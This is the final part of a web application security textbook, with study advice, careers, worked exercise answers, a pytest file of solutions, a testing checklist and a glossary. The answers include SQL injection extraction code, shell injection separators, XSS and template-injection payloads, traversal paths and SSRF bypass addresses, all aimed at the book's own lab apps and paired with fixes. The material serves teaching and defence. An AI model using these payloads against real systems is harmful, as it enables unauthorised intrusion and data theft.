1. **Foundations (weeks 1 to 4).** Work through Chapters 1 to 5, set up the labs, and become fluent in Burp's Proxy and Repeater. Complete the Apprentice labs in the Web Security Academy for SQL injection, XSS, access control, authentication and path traversal.
2. **Core flaws (months 2 to 3).** Work through Part II with the book's labs, then the matching Practitioner labs. Solve Juice Shop challenges up to three or four stars without reading solutions first. Read the source of each DVWA module at every level.
3. **Depth (months 4 to 6).** Pick two topics, perhaps access control and business logic, and go deep: every Academy lab in those topics, disclosed reports about them, and research write-ups. Start on a vulnerability disclosure program with wide scope, applying exactly the method of Chapter 5.
4. **Specialisation.** Choose where you want to excel: APIs, authentication and single sign-on, client-side and browser flaws, cloud-hosted applications, or source code review. Each has its own body of research.

Capture-the-flag competitions sharpen speed and creativity; the CTF book in this series covers them. Treat them as training, and remember that real applications reward patience and understanding of business logic more than puzzle-solving tricks.

### 19.2 Certifications

Certifications are optional for bug bounties, where results speak, but useful for employment. Two are especially relevant to this book:

- **Burp Suite Certified Practitioner (BSCP)** from PortSwigger: a practical exam in which you exploit two web applications in four hours, built on the Web Security Academy material. Unlike everything else in this book, the exam requires an active Burp Suite Professional subscription ([BSCP](https://portswigger.net/web-security/certification), [how the exam works](https://portswigger.net/web-security/certification/how-it-works)).
- **OffSec Web Expert (OSWE)**, from the WEB-300 course: white-box testing, in which you review application source code to find and chain flaws, assessed by a 48-hour proctored exam ([OSWE](https://www.offsec.com/courses/web-300/)).

Choose a certification for what preparing for it teaches you, not for the letters.

### 19.3 Habits that work

- **Keep a knowledge base.** Write up every lab, technique and finding in your own words: what the flaw was, how you found it, what the fix is. Your notes become your most valuable tool.
- **Read the source when you can.** Open-source applications let you see exactly how features work; white-box review finds flaws that black-box testing misses.
- **Follow research.** PortSwigger Research, the annual community vote on the top ten web hacking techniques, OWASP project updates and researchers' blogs show where the field is moving.
- **Automate the boring parts, carefully.** Scripts that organise notes or replay your own test requests save time. Automation pointed at targets must respect each program's limits, and many programs forbid it entirely. AI-assisted tools are no exception: you remain responsible for every request they send.
- **Review your misses.** When a report comes back as a duplicate, read the original if it is disclosed, and ask what you could have tested first.

### 19.4 Careers

Web testing skills lead to several roles:

- **Application security engineer:** works inside a company to secure its software through design review, code review, tooling and training. The "fix" half of every chapter in this book is this job.
- **Penetration tester or security consultant:** tests clients' applications under contract, writes reports, and advises on fixes.
- **Security researcher:** finds new classes of flaw and publishes research, often at a security vendor.
- **Bug bounty hunter:** a full-time living for a small number of people and a valuable side income or training ground for many more. Income is irregular, so most people combine it with one of the roles above.
- **Developer with security depth:** possibly the most valuable of all, because flaws that are never written never need finding.

### 19.5 Look after yourself

Bug bounty work can be isolating and unpredictable: weeks without a valid finding, duplicates by minutes, disagreements over severity. Set your own goals around learning rather than payouts, take breaks, and find a community: local OWASP chapters, conferences and online groups, where researchers share techniques and support.

### 19.6 The principles to carry forward

Every chapter of this book comes back to a few ideas:

1. Get written permission, stay in scope, and do the minimum needed to prove impact.
2. The client controls every byte of every request; the server must check everything that matters.
3. Keep code and data apart: parameterize, encode on output, avoid interpreters.
4. Authorize every object and every function on every request.
5. Pair every attack with its fix, and prove the fix with a test.
6. Report clearly, honestly and privately, and give owners time to fix.

### 19.7 Exercises

1. Write a six-month learning plan for yourself, with one measurable goal per month.
2. Pick one Web Security Academy topic you have not studied and complete every Apprentice lab in it. Write up each lab in your own words.
3. Choose a vulnerability disclosure program with wide scope and write a one-page test plan for it using Chapter 5, without testing yet. Which features would you study first, and why?
4. Read three publicly disclosed bug bounty reports for flaws covered in this book. For each, note what made the report clear or unclear.
5. Write down, in your own words, the personal rules you will follow when testing. Keep them where you will see them.

## Appendix A: Answers to the exercises

Answers that involve code point to a test in `tests/test_answers.py`, reproduced in full at the end of this appendix and run with the rest of the suite. Open-ended exercises have guidance rather than a single answer.

### Chapter 1

1. Written authorization from someone entitled to give it, normally the company's security or IT leadership, not your friend or their boss's verbal agreement. It should state scope, allowed techniques, a time window, contacts and data-handling rules (Section 1.3). Without it, do not start.
2. Stop testing that endpoint. Record the minimum evidence (one request and a redacted response showing the field exists). Do not download or keep other customers' data. Report immediately through the program's channel, saying exactly what you accessed. Delete anything you saved once the report is resolved.
3. The policy only guides US federal prosecutors; it does not authorize access, cannot stop civil lawsuits or state charges, and does not apply in other countries. Testing a site with no program is still unauthorized access.
4. Open-ended. Look for a disclosure policy, `security.txt`, a safe harbor statement, and an out-of-scope list.

### Chapter 2

1. `GET /search?q=a%26b%3Dc HTTP/1.1` with a `Host` header. The browser encodes `&` and `=`. Unencoded, `q=a&b=c` would be parsed as two parameters: `q` with value `a` and `b` with value `c`.
2. Only `https://shop.example`, which has the same scheme, host and default port (443). `http://shop.example` differs in scheme, `https://api.shop.example` in host, and `https://shop.example:8443` in port.
3. `HttpOnly` (stops scripts reading it, limiting XSS damage), `Secure` (stops it travelling over plain HTTP) and `SameSite` (limits cross-site sending, a CSRF defence). An expiry is also worth setting deliberately.
4. Open-ended. Typical trust boundaries: browser to API, API to database, API to a third-party payment service.

### Chapter 3

1. Practical. If tests fail, check that the virtual environment is active and the versions in `requirements.txt` are installed.
2. Practical. The Angular front end defines a route for the score board, which you can find by searching the main JavaScript bundle for `score`.
3. At Low, the input is appended to a `ping` command with no filtering, so `; whoami` runs a second command and prints the web server's user.
4. Without `127.0.0.1:`, Docker publishes the port on all interfaces, so anyone on the same network could reach a deliberately vulnerable application and attack your machine through it.

### Chapter 4

1. Practical. External sites still pass through the proxy but are hidden from the filtered view.
2. The vulnerable response contains `<b>hi</b>` unchanged in both places it is echoed; the fixed response contains `&lt;b&gt;hi&lt;/b&gt;` and carries a `Content-Security-Policy` header.
3. `{"user":"alice","role":"user"}`: a Base64-encoded JSON object, the kind of value often found in cookies or token payloads.
4. Pitchfork, which steps through the username and password lists together, giving exactly ten pairs. Cluster bomb would try every username with every password, a hundred requests, most of them pointless.

### Chapter 5

1. Open-ended. Features include search, basket, checkout, reviews, feedback, login, registration, password reset, order tracking, deluxe membership and the score board; endpoints include `/rest/products/search`, `/api/Feedbacks`, `/rest/basket/{id}`, `/rest/user/login` and `/api/Users`.
2. Werkzeug's development server adds a `Server: Werkzeug/... Python/...` header, and an unknown path such as `/` returns Werkzeug's standard HTML 404 page ("The requested URL was not found on the server..."). A hardened deployment would sit behind a production server and reverse proxy that do not reveal versions.
3. Example:

   ```text
   Contact: mailto:security@shop.example
   Expires: 2027-11-23T00:00:00.000Z
   Policy: https://shop.example/security-policy
   Preferred-Languages: en
   Canonical: https://shop.example/.well-known/security.txt
   ```

4. A reasonable order: login and password change (account takeover), basket (access control and logic, money), order history (other customers' data), search (injection), feedback form (stored XSS, identity spoofing), with the reasoning based on Section 5.4.

### Chapter 6

1. `x' UNION SELECT sqlite_version(), 0--`. A UNION requires both queries to return the same number of columns, and the product query returns two. See `test_6_1_union_returns_database_version`.
2. A linear search over 16 hex characters needs up to 16 requests per character, 128 for eight characters. A binary search using `<=` comparisons needs about 4 per character, 32 in total. See `extract_hash_prefix` and `test_6_2_binary_search_extraction`.
3. Map the user's choice through an allowlist and bind values as parameters. See `search_sorted` and `test_6_3_sort_allowlist`.
4. ORMs protect their normal query builders, but every ORM has raw SQL functions, and string formatting there is just as injectable. Identifiers such as sort columns also cannot be parameterized, so they need allowlists.
5. Escaping protects quotes inside strings; in `WHERE user_id = $id` there are no quotes to escape, so `1 OR 1=1` or a UNION works without any quote character. Intercept the dropdown's `POST` in Burp and edit the `id` value.

### Chapter 7

1. `| id`, `&& id` and a newline (`%0a` in a URL) run `id` and show its output in the vulnerable version. `$(id)` and backticks run it too, but its output becomes `getent`'s arguments and never appears; confirm those with a delay such as `$(sleep 3)`. The fixed version rejects all of them because they fail the host name pattern. See `test_7_1_other_separators`.
2. Validation and safe execution protect against different mistakes. A future developer may loosen the pattern, add a new input, or reuse the helper elsewhere; with `shell=True`, any gap becomes code execution. Without a shell, a bad value is only a failed lookup.
3. `Hello 7777777!`: the engine multiplied a string, which Python allows and Twig does not, pointing to Jinja2. See `test_7_3_jinja_string_multiplication`.
4. Body: `{"username": "admin", "password": {"$ne": null}}`. Fix, in JavaScript: `if (typeof req.body.username !== "string" || typeof req.body.password !== "string") return res.status(400).end();` and then compare a password hash, not the raw value, in application code.
5. `.docx` files are zipped XML, so the importer parses XML that the uploader controls. Build a `.docx` in your lab, add a DTD with an external entity to `docProps/core.xml` where the title lives, re-zip it, upload it to a lab copy of the importer, and see whether the title shows the entity's content.

### Chapter 8

1. Payload `';alert(1);//`. Fix with `json.dumps` and escape `<` as `\u003c` so `</script>` cannot end the block. See `js_context_fixed` and `test_8_1_js_context`.
2. Inline event handlers such as `onerror` count as inline script. Under a CSP whose `script-src` lacks `'unsafe-inline'`, browsers refuse to run them.
3. `<img src=x onerror=alert(1)>` and `<svg onload=alert(1)>`, which contain no `<script>` at all, and the nested `<scr<script>ipt>`, which becomes `<script>` after the removal. See `test_8_3_naive_filter_bypasses`.
4. Source: `location.hash`. Sink: `innerHTML`. `textContent` treats the value as text, so the browser never parses it as HTML.
5. Input-time encoding assumes one output context. A name stored as `O&#39;Brien` displays wrongly in a CSV export, a JSON API or an email, and if it is later placed in a JavaScript context the HTML encoding gives no protection. Encode on output, for the context in hand.

### Chapter 9

1. Model it on `get_invoice`: look up the invoice, return `404` if it is missing or not owned by the caller (admins excepted), otherwise delete it. Tests: Alice's `DELETE /api/invoices/102` returns `404` and the invoice still exists; Bob's returns success.
2. See `find_invoice_for` and `test_9_2_scoped_lookup`. In a database, the equivalent is `WHERE id = ? AND owner_id = ?`.
3. `404` for another user's invoice hides whether the object exists, preventing enumeration. `403` for the admin endpoint is acceptable because the endpoint's existence is not secret, and it tells legitimate users clearly that they lack permission.
4. Shared links and URLs in emails, IDs returned in other API responses (search results, comments, activity feeds), browser history and logs, and referrer headers sent to third parties.
5. Practical. Record the original request, the single value you changed, and the response showing another user's basket.

### Chapter 10

1. `sub`, `role` and `exp`. An attacker would most want to change `role` (privilege) and `sub` (identity).
2. `==` on strings can stop at the first differing character, so response time can leak how much of a guess was right. `hmac.compare_digest` takes the same time regardless.
3. See `test_10_3_expired_token_rejected`. PyJWT checks `exp` automatically when verifying.
4. The attacker requests a reset for the victim with `Host: attacker.example`. The victim receives a genuine email from the real site with a link to `attacker.example`. Because the email is real, and perhaps expected after an unexplained reset notice, the victim clicks, sending the token to the attacker, who uses it on the real site.
5. A server meant to verify RS256 signatures with a public key is sent an HS256 token whose HMAC was computed with that public key as the secret; if the library lets the token choose the algorithm, it verifies the HMAC with the same public key and accepts it. The public key is public, so anyone can forge tokens. In PyJWT, `jwt.decode(token, key, algorithms=["RS256"])` prevents it.

### Chapter 11

1. Practical. Against the vulnerable version the email changes, provided the browser sends the cookie (see the note in the exercise about Chromium's `Lax` default). Against the fixed version, the request fails with `403` because the form has no CSRF token, and `SameSite=Lax` stops the browser sending the session cookie on a cross-site `POST`.
2. See `origin_allowed` and `test_11_2_origin_check`. Parse the origin, require `https` and the default port, and compare host names exactly or by a dot-prefixed suffix.
3. A normal string comparison can return faster when early characters differ, which in principle leaks the token through timing. Constant-time comparison removes that signal.
4. Yes. `Lax` cookies are sent on top-level `GET` navigations from other sites, so a link or a redirect to that URL deletes the account. State-changing actions must not use `GET`.
5. Practical. Frame `http://127.0.0.1:5000/api/account` in an `<iframe style="opacity:0.5">`. The fixed version's `frame-ancestors 'none'` and `X-Frame-Options: DENY` make the browser refuse to render it.

### Chapter 12

1. See `test_12_1_more_blocked_urls`: octal `0177.0.0.1`, short `127.1`, `0.0.0.0`, IPv4-mapped IPv6 `[::ffff:127.0.0.1]`, user-info `public.example@127.0.0.1`, carrier-grade NAT `100.64.0.1` and unique-local IPv6 `[fd00::1]`.
2. Start an `HTTPServer` whose handler answers `302` with `Location` set to the internal service's URL. The vulnerable endpoint follows the redirect and returns the secret. The fixed endpoint's opener refuses redirects, and its check would reject the loopback address anyway.
3. The attacker's DNS server first answers with a public IP, so the check passes, then with an internal IP when the application resolves the name again to connect. Connecting to the IP that was checked removes the second lookup.
4. If the HTML rendering engine fetches resources, a company name containing `<img src="http://169.254.169.254/...">` or an `<iframe>` makes the server fetch it. Test in a lab copy of the generator, pointing at a local listener you run.
5. The network refuses connections to internal addresses whatever the application decides, so a validation bug becomes a failed request instead of a breach.

### Chapter 13

1. The absolute path and `..%2Fconfig.ini` both work against the vulnerable version; the query string is URL-decoded before the application sees it, so encoding makes no difference there. `docs/../../config.ini` fails only because the intermediate `docs/docs/` folder does not exist. The fixed version rejects all three. See `test_13_1_traversal_variants`.
2. Read the stream up to 2 MB plus one byte and reject the upload if more remains, or set Flask's `MAX_CONTENT_LENGTH`. Test with a 2 MB + 1 byte PNG-headed payload.
3. A polyglot is a file that is valid in two formats at once, such as a real PNG header followed by PHP code. Magic bytes pass, and if the server executes files in that folder by extension or configuration, the PHP runs. Storing outside the web root removes the risk.
4. See `safe_join` and `test_13_4_safe_join`.
5. SVG files can contain script; opened directly from the site's own origin, they run as stored XSS. Fixes: serve uploads from a separate domain, convert SVGs to PNG, or sanitise them and send `Content-Disposition: attachment` with a restrictive CSP.

### Chapter 14

1. Open-ended. Examples: request `/.git/HEAD`, `/.env` and common backup names; check response headers; trigger errors with malformed input; check `/server-status`, `/actuator` and `/metrics`; try default credentials on admin pages; send `OPTIONS` and `TRACE`; check cookie flags; check directory listing on static folders; check TLS and `Strict-Transport-Security`.
2. It decodes to bytes starting `\x80\x04` (pickle protocol 4, the default up to Python 3.13; Python 3.14 moves to protocol 5) and containing the module and class names `labs.integrity` and `Prefs`.
3. Before the `try`, add: `if not isinstance(order.get("total"), (int, float)) or order["total"] <= 0: return jsonify(approved=False, error="invalid total"), 400`. Booleans are a subclass of `int` in Python, so also reject `isinstance(order["total"], bool)`.
4. A version number alone shows only that a vulnerability might exist. It becomes a report when you show the vulnerable code path is used in this application and demonstrate impact, for example an XSS through the vulnerable jQuery function on an in-scope page.
5. Log logins (success and failure), password and MFA changes, access control failures, and payment or refund actions. Never log passwords (or session tokens, or full card numbers).

### Chapter 15

1. Without the sleep the window is tiny, and in-process tests may succeed rarely or never. Real servers often have wider windows because of database and network latency, but some races need precise timing, which is why the single-packet technique was developed.
2. See `make_card_app` and `test_15_2_atomic_update`: one conditional `UPDATE` and a check of `rowcount`.
3. Fractional quantities such as `0.01` (a course for 2.00) and very large quantities. The fixed version rejects both. Both versions crash with a server error on an unknown SKU, which is itself worth fixing with a `400` response.
4. Self-referral with throwaway accounts (require verified, unique payment methods or phone numbers), referral chains of fake accounts (cap rewards per referrer and delay payout until real activity), and racing the reward step (make the award atomic and idempotent).
5. When two requests arrive together, both pass the check before either records its effect, so a rule like "one per customer" is broken and the business loses money or inventory. Attackers can trigger that timing deliberately and repeatably.

### Chapter 16

1. Add a route that reads a caller ID from a header (standing in for real authentication), returns all fields when it matches the requested ID, and `PUBLIC_FIELDS` otherwise. Test both cases plus an unknown ID.
2. Clamping keeps clients that send large values working while protecting the server. Rejecting is better when silent changes could mislead a client, for example an export that must be complete.
3. Example:

   ```graphql
   # not run: illustration for a hypothetical API
   mutation {
     a: verifyCode(code: "000001") { ok }
     b: verifyCode(code: "000002") { ok }
     c: verifyCode(code: "000003") { ok }
   }
   ```

   A rate limit that counts HTTP requests sees one request, but the server performs three verifications.
4. Open-ended. For example, API1: request another user's basket by ID; API3: inspect `/api/Users` responses for fields the interface hides; API4: test page sizes on product search.
5. API1 is about which objects you can reach: reading invoice 102 when you own 101. API3 is about which properties of an object you can read or write: seeing your own record's `password_hash`, or setting your own `role`.

### Chapter 17

1. Open-ended.
2. Missing `X-Frame-Options` on a marketing page: usually excluded. XSS stealing CSRF tokens on the main app: accepted, likely medium or high. IDOR exposing invoices: accepted, likely high. The `.git` folder on an out-of-scope staging host: not covered; do not test further, and only report it if the program explicitly invites reports about out-of-scope assets.
3. Open-ended. A typical vector is given in Section 18.2.
4. Do not test it further. The host belongs to a third party and is excluded. If the program accepts reports of third-party issues, report what you observed without further testing; otherwise, consider telling the third-party provider through its own disclosure channel.
5. Full safe harbor means the program commits to all the elements that make good-faith research clearly authorized; partial safe harbor means that commitment is weaker. It tells you how much legal assurance you have before you start.

### Chapter 18

1. Open-ended. Use the structure of Section 18.2, with the `PATCH /api/me` request and the follow-up request to `/api/admin/users`.
2. Example: "Reflected XSS in `/search?q=` lets an attacker run script in a logged-in user's session. The `q` parameter is echoed into the page without encoding, so a crafted link runs JavaScript that can read the user's account page and submit forms as them."
3. Whether your session or token expired; whether the test account still exists and has the needed state; and whether triage is using the exact request you sent, including headers such as `Authorization`.
4. Open-ended. State the product and version, the feature, a one-line description of the impact, an offer to share full details through a secure channel, and your proposed timeline.
5. It shows good faith and respect for users' privacy, helps the organisation assess any data exposure obligations, and protects you if questions arise later.

### Chapter 19

All open-ended.

### Code for the answers

```python
"""Worked solutions to the coding exercises, run as tests (Appendix A)."""
import json
import sqlite3
import threading
import time
from pathlib import Path

import jwt
import pytest
from flask import Flask, jsonify
from markupsafe import escape

from labs import auth, files, injection, sqli, ssrf


# Exercise 6.1: UNION payload returning the SQLite version.
def test_6_1_union_returns_database_version():
    client = sqli.create_app(secure=False).test_client()
    payload = "x' UNION SELECT sqlite_version(), 0--"
    rows = client.get("/products", query_string={"category": payload}).get_json()["products"]
    assert rows[0]["name"].count(".") == 2  # e.g. "3.45.1"


# Exercise 6.2: extract the first 8 hex characters of the admin hash with a binary search.
def extract_hash_prefix(client, length=8):
    value = ""
    requests_sent = 0
    for pos in range(1, length + 1):
        lo, hi = 0, 15                        # index into "0123456789abcdef"
        alphabet = "0123456789abcdef"
        while lo < hi:                        # about 4 requests per character, not 16
            mid = (lo + hi) // 2
            cond = (f"(SELECT substr(password_hash,{pos},1) FROM users "
                    f"WHERE username='admin') <= '{alphabet[mid]}'")
            requests_sent += 1
            payload = f"Gifts' AND ({cond})--"
            if client.get("/products", query_string={"category": payload}).get_json()["products"]:
                hi = mid
            else:
                lo = mid + 1
        value += alphabet[lo]
    return value, requests_sent


def test_6_2_binary_search_extraction():
    client = sqli.create_app(secure=False).test_client()
    value, sent = extract_hash_prefix(client)
    assert value == sqli._hash("S3cret-admin-pass!")[:8]
    assert sent <= 8 * 4


# Exercise 6.3: safe user-chosen sort column via an allowlist.
SORT_COLUMNS = {"price": "price", "name": "name"}


def search_sorted(db, category, sort):
    column = SORT_COLUMNS.get(sort, "name")   # unknown values fall back to a default
    return db.execute(f"SELECT name, price FROM products WHERE category = ? ORDER BY {column}",
                      (category,)).fetchall()


def test_6_3_sort_allowlist():
    db = sqlite3.connect(":memory:")
    sqli._seed(db)
    assert search_sorted(db, "Gifts", "price")[0][0] == "Cipher wheel"
    assert search_sorted(db, "Gifts", "price; DROP TABLE users--")[0][0] == "Cipher wheel"
    assert db.execute("SELECT count(*) FROM users").fetchone()[0] == 2


# Exercise 7.1: other shell separators.
@pytest.mark.parametrize("sep", ["| id", "&& id", "$(id)", "`id`", "\nid"])
def test_7_1_other_separators(sep):
    vulnerable = injection.create_app(secure=False).test_client()
    out = vulnerable.get("/lookup", query_string={"host": "localhost " + sep}).get_json()["output"]
    fixed = injection.create_app(secure=True).test_client()
    assert fixed.get("/lookup", query_string={"host": "localhost " + sep}).status_code == 400
    # $(id) and `id` are substituted into getent's arguments, so their output may not
    # be printed; the others print it. All of them run `id`.
    if sep in ("| id", "&& id", "\nid"):
        assert "uid=" in out


# Exercise 7.3: identifying Jinja2.
def test_7_3_jinja_string_multiplication():
    client = injection.create_app(secure=False).test_client()
    assert b"Hello 7777777!" in client.get("/greet", query_string={"name": "{{7*'7'}}"}).data


# Exercise 8.1: a JavaScript string context and its fix.
def js_context_vulnerable(q):
    return f"<script>var q = '{q}';</script>"


def js_context_fixed(q):
    # json.dumps produces a valid JS string literal; escaping "<" stops "</script>"
    # from closing the script block early.
    return "<script>var q = " + json.dumps(q).replace("<", "\\u003c") + ";</script>"


def test_8_1_js_context():
    payload = "';alert(1);//"
    assert "var q = '';alert(1);//';" in js_context_vulnerable(payload)
    fixed = js_context_fixed(payload)
    assert fixed == "<script>var q = \"';alert(1);//\";</script>"
    assert "</script><script>" not in js_context_fixed("</script><script>alert(1)</script>")


# Exercise 8.3: payloads that survive a filter removing the literal "<script>".
def naive_filter(value):
    return value.replace("<script>", "")


@pytest.mark.parametrize("payload", ["<img src=x onerror=alert(1)>",
                                     "<scr<script>ipt>alert(1)</script>",
                                     "<svg onload=alert(1)>"])
def test_8_3_naive_filter_bypasses(payload):
    out = naive_filter(payload)
    assert "onerror" in out or "onload" in out or "<script>" in out
    assert "<" not in str(escape(out))  # real output encoding neutralises all of them


# Exercise 9.2: ownership enforced in the lookup itself.
def find_invoice_for(invoices, invoice_id, user):
    if user["role"] == "admin":
        return invoices.get(invoice_id)
    invoice = invoices.get(invoice_id)
    return invoice if invoice and invoice["owner_id"] == user["id"] else None


def test_9_2_scoped_lookup():
    from labs.access import INVOICES
    alice = {"id": 1, "role": "user"}
    assert find_invoice_for(INVOICES, 101, alice)["id"] == 101
    assert find_invoice_for(INVOICES, 102, alice) is None


# Exercise 10.3: expired tokens are rejected by the fixed lab.
def test_10_3_expired_token_rejected():
    client = auth.create_app(secure=True).test_client()
    expired = jwt.encode({"sub": "alice", "role": "user", "exp": int(time.time()) - 10},
                         auth.STRONG_KEY, algorithm="HS256")
    client.set_cookie("session", expired)
    assert client.get("/api/whoami").status_code == 401


# Exercise 11.2: a correct origin check for a site and its subdomains.
def origin_allowed(origin: str) -> bool:
    from urllib.parse import urlsplit
    parts = urlsplit(origin)
    if parts.scheme != "https" or parts.port not in (None, 443) or parts.path not in ("", "/"):
        return False
    host = parts.hostname or ""
    return host == "shop.example" or host.endswith(".shop.example")


@pytest.mark.parametrize("origin,expected", [
    ("https://shop.example", True),
    ("https://admin.shop.example", True),
    ("https://evilshop.example", False),
    ("https://shop.example.evil.example", False),
    ("http://shop.example", False),
    ("null", False),
])
def test_11_2_origin_check(origin, expected):
    assert origin_allowed(origin) is expected


# Exercise 12.1: more internal URLs the fixed check rejects.
@pytest.mark.parametrize("url", ["http://0177.0.0.1/", "http://127.1/", "http://0.0.0.0/",
                                 "http://[::ffff:127.0.0.1]/", "http://public.example@127.0.0.1/",
                                 "http://100.64.0.1/", "http://[fd00::1]/"])
def test_12_1_more_blocked_urls(url):
    with pytest.raises(ValueError):
        ssrf.check_url(url)


# Exercise 13.1: traversal variants against the download endpoint.
def test_13_1_traversal_variants(tmp_path):
    (tmp_path / "config.ini").write_text("db_password=lab-only")
    vulnerable = files.create_app(tmp_path, secure=False).test_client()
    fixed = files.create_app(tmp_path, secure=True).test_client()
    attempts = [str(tmp_path / "config.ini"), "docs/../../config.ini", "..%2Fconfig.ini"]
    results = {a: vulnerable.get("/download?file=" + a).status_code for a in attempts}
    assert results[str(tmp_path / "config.ini")] == 200   # absolute path ignores the base
    assert results["..%2Fconfig.ini"] == 200              # decoded before the app sees it
    assert results["docs/../../config.ini"] == 404        # fails only because docs/docs/ does not exist
    assert all(fixed.get("/download?file=" + a).status_code == 404 for a in attempts)


# Exercise 13.4: safe_join.
def safe_join(base: Path, name: str) -> Path:
    target = (base / name).resolve()
    if not target.is_relative_to(base.resolve()):
        raise ValueError(f"path escapes base folder: {name}")
    return target


def test_13_4_safe_join(tmp_path):
    assert safe_join(tmp_path, "a/b.txt") == (tmp_path / "a" / "b.txt").resolve()
    for bad in ["../x", "/etc/passwd", "a/../../x"]:
        with pytest.raises(ValueError):
            safe_join(tmp_path, bad)


# Exercise 15.2: an atomic conditional UPDATE instead of a Python lock.
def make_card_app(db_path):
    app = Flask(__name__)
    setup = sqlite3.connect(db_path)
    setup.execute("CREATE TABLE cards (id INTEGER PRIMARY KEY, balance REAL)")
    setup.execute("INSERT INTO cards VALUES (1, 50.0)")
    setup.commit()
    setup.close()

    @app.post("/giftcard/redeem")
    def redeem():
        db = sqlite3.connect(db_path, timeout=10, isolation_level=None)
        changed = db.execute("UPDATE cards SET balance = balance - 50 "
                             "WHERE id = 1 AND balance >= 50").rowcount
        db.close()
        if changed == 0:
            return jsonify(error="card already used"), 409
        return jsonify(credited=50.0)

    return app


def test_15_2_atomic_update(tmp_path):
    from tests.test_logic import fire_in_parallel
    app = make_card_app(tmp_path / "cards.db")
    codes = fire_in_parallel(app, n=10)
    assert codes.count(200) == 1 and codes.count(409) == 9
    balance = sqlite3.connect(tmp_path / "cards.db").execute(
        "SELECT balance FROM cards WHERE id = 1").fetchone()[0]
    assert balance == 0.0
```

## Appendix B: Web testing checklist

Use this as a reminder, not a script. Every item applies only to systems you are authorized to test, within the scope and rules you have been given. WSTG identifiers point to the matching section of the OWASP Web Security Testing Guide v4.2.

### Before testing

- [ ] Written authorization or program policy read in full; scope, exclusions and banned techniques noted (Chapters 1 and 17)
- [ ] Burp scope set and in-scope filter on (Chapter 4)
- [ ] At least two test accounts per role created
- [ ] Rate limits and identifying headers required by the program configured

### Mapping (WSTG-INFO)

- [ ] Features, roles and entry points listed (Chapter 5)
- [ ] JavaScript bundles searched for routes and API paths
- [ ] `robots.txt`, `sitemap.xml`, `/.well-known/security.txt` and API documentation checked
- [ ] Technology stack fingerprinted

### Injection (WSTG-INPV)

- [ ] SQL: quotes, boolean pairs and time delays in every parameter that may reach a database (Chapter 6)
- [ ] OS commands: separators and time delays where the app may call system tools (Chapter 7)
- [ ] Templates: `{{7*7}}` and other engines' syntax in reflected fields (Chapter 7)
- [ ] XML: external entities in XML bodies, SVG and Office uploads (Chapter 7)
- [ ] NoSQL: operator objects in JSON and form parameters (Chapter 7)

### Cross-site scripting (WSTG-INPV, WSTG-CLNT)

- [ ] Canary string traced to every output context (Chapter 8)
- [ ] Context-specific payloads tested; stored inputs checked where others view them
- [ ] Front-end JavaScript reviewed for DOM sources reaching sinks
- [ ] Content Security Policy present and strict

### Access control (WSTG-ATHZ)

- [ ] Every request replayed with a lower-privileged and an anonymous session (Chapter 9)
- [ ] Object IDs swapped between accounts in paths, queries, bodies and headers
- [ ] Hidden admin and older API paths tried directly
- [ ] Extra fields (`role`, `isAdmin`, `balance`) sent in create and update requests
- [ ] File paths tested for traversal (Chapter 13)

### Authentication and sessions (WSTG-ATHN, WSTG-SESS)

- [ ] Login, registration and reset responses compared for user enumeration (Chapter 10)
- [ ] Gentle check for rate limiting on login, reset and MFA code entry
- [ ] Reset tokens checked for predictability, expiry, single use and `Host` header use
- [ ] Session ID changes at login; logout and password change end sessions
- [ ] Cookie flags: `HttpOnly`, `Secure`, `SameSite`
- [ ] JWTs: signature verified, `alg` pinned, key strength, `exp` enforced

### Cross-site and cross-origin (WSTG-SESS, WSTG-CLNT)

- [ ] State-changing requests checked for CSRF tokens and `SameSite` cookies (Chapter 11)
- [ ] `Origin` header varied to test CORS responses
- [ ] Framing protection on sensitive pages

### Server-side requests and files

- [ ] Every URL-taking feature tested for SSRF against a lab listener (Chapter 12)
- [ ] Upload features tested for type, name, path and size handling (Chapter 13)
- [ ] Archive imports tested for zip slip

### Configuration, components and errors (WSTG-CONF, WSTG-ERRH, WSTG-CRYP)

- [ ] Exposed files, debug pages, default credentials and directory listings (Chapter 14)
- [ ] Security headers and TLS settings
- [ ] Component versions noted and only reported with proven impact
- [ ] Malformed input and missing fields sent to find error leaks and fail-open logic
- [ ] Serialized objects in cookies or parameters identified

### Logic and APIs (WSTG-BUSL, WSTG-APIT)

- [ ] Prices, quantities, discounts and workflow steps manipulated (Chapter 15)
- [ ] Limit-overrun races tested with small parallel batches on your own accounts
- [ ] API responses inspected for excess fields; page sizes and resource limits tested (Chapter 16)
- [ ] GraphQL introspection, per-field authorization and batching checked

### Reporting

- [ ] One report per flaw, with reproduction steps, raw requests, impact and fix (Chapter 18)
- [ ] Data accessed listed; saved data deleted after resolution

## Appendix C: Glossary

| Term | Meaning |
| --- | --- |
| Access control | Rules deciding what an authenticated user may do or see. Also called authorization. |
| Algorithm confusion | A JWT attack that makes a server verify a token with the wrong algorithm, such as HS256 instead of RS256. |
| API | Application programming interface; here, an HTTP interface that programs call, usually with JSON. |
| ASVS | OWASP Application Security Verification Standard, a list of security requirements for applications. |
| Blind injection | Injection where the response does not show data; answers are inferred from behaviour or timing. |
| BOLA | Broken object level authorization; API term for IDOR. |
| Bug bounty program | An invitation to report flaws in named systems, with rewards and rules. |
| Burp Suite | PortSwigger's intercepting proxy and toolkit for web testing. |
| Clickjacking | Tricking a user into clicking on a hidden, framed page. |
| Content Security Policy (CSP) | A response header that tells the browser which scripts and other resources a page may load and run. |
| Coordinated disclosure | Reporting a flaw privately and publishing only after a fix or agreed deadline. |
| CORS | Cross-Origin Resource Sharing; headers that let a server allow other origins to read its responses. |
| CSRF | Cross-site request forgery; making a victim's browser send an authenticated request it did not intend. |
| CVE | Common Vulnerabilities and Exposures; public identifiers for known vulnerabilities. |
| CVSS | Common Vulnerability Scoring System, FIRST's 0 to 10 severity scale; version 4.0 dates from 2023. |
| Deserialization | Rebuilding objects from stored or transmitted data; unsafe with untrusted input in some formats. |
| DOM XSS | XSS caused by front-end JavaScript moving attacker-controlled data into a dangerous sink. |
| Duplicate | A bug bounty report of a flaw someone else reported first. |
| IDOR | Insecure direct object reference; access to an object by ID without an ownership check. |
| Intruder | Burp tool that sends many variations of a request. |
| JWT | JSON Web Token; a signed, Base64url-encoded set of claims. |
| Mass assignment | Copying all request fields into a data model, letting users set fields they should not. |
| Origin | The scheme, host and port of a URL; the unit of the same-origin policy. |
| OWASP | Open Worldwide Application Security Project, a non-profit producing security standards, tools and guides. |
| Parameterized query | A query whose values are sent separately from the SQL text, preventing SQL injection. |
| Path traversal | Using `../` or absolute paths to reach files outside an intended folder. |
| Race condition | A flaw whose outcome depends on the timing of concurrent requests. |
| Repeater | Burp tool for editing and resending individual requests. |
